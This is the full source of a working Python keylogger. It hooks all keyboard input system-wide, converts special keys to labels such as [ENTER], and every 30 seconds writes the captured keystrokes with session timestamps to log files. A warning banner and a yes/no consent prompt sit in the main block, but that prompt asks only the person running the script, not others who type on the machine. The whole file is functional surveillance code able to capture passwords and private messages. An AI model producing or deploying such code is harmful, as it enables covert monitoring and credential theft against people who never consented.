import keyboard
import datetime
import os
from threading import Timer
from sys import platform

class Keylogger:
    def __init__(self, interval=60, log_file="keylog.txt"):
        self.interval = interval
        self.log_file = log_file
        self.log = ""
        self.start_dt = datetime.datetime.now()
        self.start_dt_str = self.start_dt.strftime("%Y-%m-%d_%H-%M-%S")
        
    def callback(self, event):
        """
        This callback is invoked whenever a keyboard event occurs
        """
        name = event.name
        if len(name) > 1:
            # Not a character, special key (e.g., ctrl, alt, etc.)
            if name == "space":
                name = " "
            elif name == "enter":
                name = "[ENTER]\n"
            elif name == "decimal":
                name = "."
            else:
                # Replace spaces with underscores
                name = name.replace(" ", "_")
                name = f"[{name.upper()}]"
        
        self.log += name
    
    def save_log(self):
        """
        Save the logged keys to a file
        """
        if self.log:
            # Create logs directory if it doesn't exist
            if not os.path.exists("logs"):
                os.makedirs("logs")
            
            # Save with timestamp in filename
            filename = f"logs/{self.start_dt_str}_{self.log_file}"
            
            with open(filename, "a", encoding="utf-8") as f:
                # Write header with start time
                f.write(f"\n\n--- Session started at {self.start_dt} ---\n")
                f.write(self.log)
                f.write(f"\n--- Session ended at {datetime.datetime.now()} ---\n")
            
            print(f"[+] Saved {len(self.log)} characters to {filename}")
            self.log = ""  # Reset log
        
        # Schedule the next save
        timer = Timer(interval=self.interval, function=self.save_log)
        timer.daemon = True
        timer.start()
    
    def start(self):
        """
        Start the keylogger
        """
        self.start_dt = datetime.datetime.now()
        
        # Start the keylogger
        keyboard.on_release(callback=self.callback)
        
        print("[+] Keylogger is running...")
        print("[!] Press Ctrl+C to stop")
        
        # Start saving logs periodically
        self.save_log()
        
        # Block the current thread
        try:
            keyboard.wait()
        except KeyboardInterrupt:
            print("\n[!] Keylogger stopped by user")
            self.save_log()  # Save any remaining logs

if __name__ == "__main__":
    # Ethical warning
    print("WARNING: This program records all keyboard input.")
    print("=" * 60)
    
    consent = input("Do you what to record all the keystrokes typed on the system? (yes/no): ")
    
    if consent.lower() == "yes":
        # Create and start keylogger
        keylogger = Keylogger(interval=30)  # Save every 30 seconds
        keylogger.start()
    else:
        print("Program terminated. Consent not given.")